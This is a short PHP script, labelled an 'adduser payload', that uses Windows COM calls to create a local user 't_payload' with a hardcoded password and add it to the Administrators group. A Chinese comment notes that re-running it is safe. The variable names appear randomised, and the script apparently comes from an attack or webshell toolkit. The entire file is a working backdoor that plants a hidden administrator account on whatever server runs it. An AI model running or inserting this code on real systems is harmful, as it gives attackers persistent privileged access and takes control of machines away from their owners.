<?php
/* adduser payload 4512cdbe */
// 机器名自适配；重复运行第二遍提示"帐户已经存在"属正常幂等
$tmy42 = gethostname();
$hl06a65 = new COM("WinNT://$tmy42");
try {
    $ude382u = $hl06a65->Create("user", "t_payload");
    $ude382u->SetPassword("P@ss123!");
    $ude382u->SetInfo();
    echo "user created\n";
} catch (Exception $e) {
    echo "create: " . $e->getMessage() . "\n";
}
$uj4nr = new COM("WinNT://$tmy42/Administrators,group");
$uj4nr->Add("WinNT://$tmy42/t_payload,user");
$uj4nr->SetInfo();
echo "group added\n";
